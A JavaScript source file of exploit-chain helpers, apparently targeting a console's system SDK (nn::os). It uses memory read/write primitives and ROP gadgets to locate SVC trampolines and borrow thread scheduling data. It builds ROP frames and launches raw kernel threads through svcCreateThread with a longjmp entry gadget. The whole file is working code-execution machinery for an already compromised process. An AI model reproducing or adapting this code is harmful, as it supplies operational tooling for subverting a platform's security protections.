/*
 * Raw thread helpers. They skip nn::os::CreateThread and go straight to the bare
 * SVC wrappers: the nn::os path hangs inside its own bookkeeping, while
 * svcCreateThread works. call_rop takes 6 arguments (x0-x5), which is exactly what
 * svcCreateThread expects.
 */

var RAW_THREAD_STACK_SIZE = 0x10000;

// ARM64 encodings: svc #0x0F is 0xD40001E1, ret is 0xD65F03C0.
var SVC_0F_ENCODING = 0xD40001E1n;
var RET_ENCODING = 0xD65F03C0n;

/*
 * Scan SDK memory around the known SVC_GetThreadCoreMask wrapper for the
 * svc #0x0F (SetThreadCoreMask) trampoline. A match only counts when a ret sits
 * on the very next instruction, which is what a standalone SVC wrapper looks
 * like. That condition rejects an svc #0x0F found mid-function or read as data.
 *
 * Returns the address of the svc instruction, or 0n when the scan fails.
 */
function findSvcSetCoreMask() {
    if (SVC_SetThreadCoreMask !== 0n) {
        return SVC_SetThreadCoreMask;
    }

    var base = SVC_GetThreadCoreMask;

    for (var off = 0; off < 0x40; off += 4) {
        var addr = base + BigInt(off);
        var instr = read32(addr);

        if (instr === SVC_0F_ENCODING) {
            var next = read32(addr + 4n);

            if (next === RET_ENCODING) {
                SVC_SetThreadCoreMask = addr;
                return addr;
            }
        }
    }

    return 0n;
}

/*
 * Pin a raw thread to one core by narrowing its affinity mask. Call it after
 * createRawWorker and before startRawWorker.
 */
function pinWorkerToCore(handle, core) {
    if (SVC_SetThreadCoreMask === 0n) {
        return 0xFFFFFFFF;
    }

    var mask = 1n << BigInt(core);
    var rc = call_rop(SVC_SetThreadCoreMask,
                      BigInt(handle), BigInt(core), mask);

    return Number(rc) >>> 0;
}

/*
 * Take a valid priority and core mask from the calling thread.
 *
 * The SDK's raw thread wrappers read the kernel handle from Thread+0x1B0
 * (confirmed in the 1.26.62 sdk module: nn::os::GetThreadPriority reads
 * `ldr w1, [x1, #0x1b0]` before calling the svc #0x0c wrapper). The current
 * Thread* comes from the TLS slot at tpidrro_el0+0x1F8 (the "current" gadget
 * bakes the same load into a three-instruction function).
 *
 * Returns { priority, core, handle, nodes }, or null when the query fails.
 */
function borrowThreadScheduling() {
    var current = 0n;

    try {
        current = call_rop(F_CurrentThread);
    } catch (e) {
        current = 0n;
    }

    if (!current || current === 0n) {
        return null;
    }

    var handle = Number(read32(current + 0x1B0n)) >>> 0;

    if (!handle || handle >= 0xFFFF8000) {
        return null;
    }

    var prioBuf = allocPage(0x10);
    write64(prioBuf, 0n);
    var rc = call_rop(SVC_GetThreadPriority, prioBuf, BigInt(handle));

    if (rc !== 0n) {
        return null;
    }

    var prio = Number(read32(prioBuf)) >>> 0;

    var maskBuf = allocPage(0x20);
    write64(maskBuf, 0n);
    write64(maskBuf + 8n, 0n);
    var rc2 = call_rop(SVC_GetThreadCoreMask, maskBuf, maskBuf + 8n, BigInt(handle));

    if (rc2 !== 0n) {
        return null;
    }

    var idealCore = Number(read32(maskBuf)) >>> 0;
    var mask = read64(maskBuf + 8n);

    if (prio === 0 || prio >= 64 || !(mask > 0n)) {
        return null;
    }

    var useCore = idealCore;

    if (useCore === 0xFFFFFFFF || useCore > 7) {
        for (var bit = 0; bit < 8; bit++) {
            if (mask & (1n << BigInt(bit))) {
                useCore = bit;
                break;
            }
        }
    }

    return { priority: prio, core: useCore, handle: handle, nodes: 1 };
}

// ----- Raw-thread frame building -----

/*
 * Build a ROP frame a raw thread can run. The chain ends with SVC_ExitThread.
 *
 * `calls` is an array of { fn, args: [x0, x1, x2, x3] }, and the result is
 * { frame, size, count }.
 */
function buildRawFrame(calls) {
    var count = calls.length;
    var tables = 0x1000;
    var stack = _frameAlignPage(tables + count * 0x100) + 0x10000;
    var size = _frameAlignPage(stack + count * FRAME_STEP + 0x4000);
    var frame = allocPage(size);

    gadgetMemset(frame, 0n, BigInt(size));

    var put = function(off, v) {
        write64(frame + BigInt(off), BigInt(v));
    };

    put(0x10, frame + BigInt(tables));
    put(0x30, _frameGetArg(calls[0], 0));
    put(0x58, GADGET_LOAD_TABLE);
    put(0x68, frame + BigInt(stack));

    for (var i = 0; i < count; i++) {
        var table = tables + i * 0x100;
        var sp = stack + i * FRAME_STEP;

        put(table, frame + BigInt(table) + 0x10n);
        put(table + 0x80, calls[i].fn);
        put(FRAME_RESULT + i * 8, FRAME_SENTINEL);

        put(sp + 8, GADGET_CALL4);
        put(sp + 0x10, _frameGetArg(calls[i], 1));
        put(sp + 0x20, _frameGetArg(calls[i], 2));
        put(sp + 0x28, _frameGetArg(calls[i], 3));
        put(sp + 0xd8, GADGET_SAVE_RESULT);
        put(sp + 0x118, frame + BigInt(FRAME_RESULT + i * 8));

        if (i + 1 < count) {
            put(sp + 0x108, frame + BigInt(tables + (i + 1) * 0x100));
            put(sp + 0xe8, _frameGetArg(calls[i + 1], 0));
            put(sp + 0x128, GADGET_LOAD_TABLE);
        } else {
            put(sp + 0x128, SVC_ExitThread);
        }
    }

    return { frame: frame, size: size, count: count };
}

// ----- Thread lifecycle -----

/*
 * Create a raw kernel thread that runs a ROP frame, without starting it.
 * Callers that relaunch workers can pass reusable buffers shaped
 * { stack, handleBuf }.
 */
function createRawWorker(frameAddr, scheduling, reusable) {

    /*
     * Callers that launch workers over and over can hand stable buffers in here.
     * Reusing them saves the 64 KiB malloc-backed stack every worker would
     * otherwise allocate on every wave.
     */
    reusable = reusable || {};
    var stack = reusable.stack ? BigInt(reusable.stack) : allocPage(RAW_THREAD_STACK_SIZE);
    gadgetMemset(stack, 0n, BigInt(RAW_THREAD_STACK_SIZE));
    var stackTop = stack + BigInt(RAW_THREAD_STACK_SIZE);

    var handleBuf = reusable.handleBuf ? BigInt(reusable.handleBuf) : allocPage(0x10);
    write64(handleBuf, 0n);

    /*
     * svcCreateThread(&out_handle, entry, arg, stack_top, priority, core).
     * call_rop takes 6 arguments and maps them straight onto x0-x5.
     */
    var rc = call_rop(SVC_CreateThread,
                      handleBuf,                          // x0: &out_handle
                      GADGET_LONGJMP,                     // x1: entry point (longjmp into ROP chain)
                      frameAddr,                          // x2: argument (frame address)
                      stackTop,                           // x3: stack top
                      BigInt(scheduling.priority),        // x4: priority
                      BigInt(scheduling.core)             // x5: processor core
    );

    if (rc !== 0n) {
        return { handle: 0, rc: Number(rc) >>> 0, stack: stack, stackTop: stackTop, handleBuf: handleBuf };
    }

    var handle = Number(read32(handleBuf)) >>> 0;

    return { handle: handle, rc: 0, stack: stack, stackTop: stackTop, handleBuf: handleBuf, started: false };
}

function startRawWorker(worker) {
    if (!worker || worker.rc !== 0 || !worker.handle || worker.started) {
        return 0xFFFFFFFF;
    }

    var startRc = call_rop(SVC_StartThread, BigInt(worker.handle));

    if (startRc !== 0n) {
        worker.rc = Number(startRc) >>> 0;
        return worker.rc;
    }

    worker.started = true;
    return 0;
}

function launchRawWorker(frameAddr, scheduling, reusable) {
    var worker = createRawWorker(frameAddr, scheduling, reusable);

    if (worker.rc !== 0) {
        return worker;
    }

    if (startRawWorker(worker) !== 0) {
        call_rop(F_CloseHandle, BigInt(worker.handle));
        worker.handle = 0;
    }

    return worker;
}

/*
 * Block on svcWaitSynchronization until the raw thread exits.
 *
 * Returns true when the thread exited, false on timeout.
 */
function waitRawThread(handle, timeoutNs, reusableWaitBuf) {
    timeoutNs = timeoutNs || 5000000000n; // 5 seconds default
    var waitBuf = reusableWaitBuf ? BigInt(reusableWaitBuf) : allocPage(0x20);
    write64(waitBuf, 0n);           // out_index
    write32(waitBuf + 8n, BigInt(handle)); // handles array (1 handle)

    var rc = call_rop(SVC_WaitSync,
                      waitBuf,                    // x0: &out_index
                      waitBuf + 8n,               // x1: handles array
                      1n,                         // x2: handle count
                      timeoutNs                   // x3: timeout in nanoseconds
    );

    return Number(rc) >>> 0;
}

// Close a raw thread handle once the thread has exited.
function closeRawThread(handle) {
    call_rop(F_CloseHandle, BigInt(handle));
}
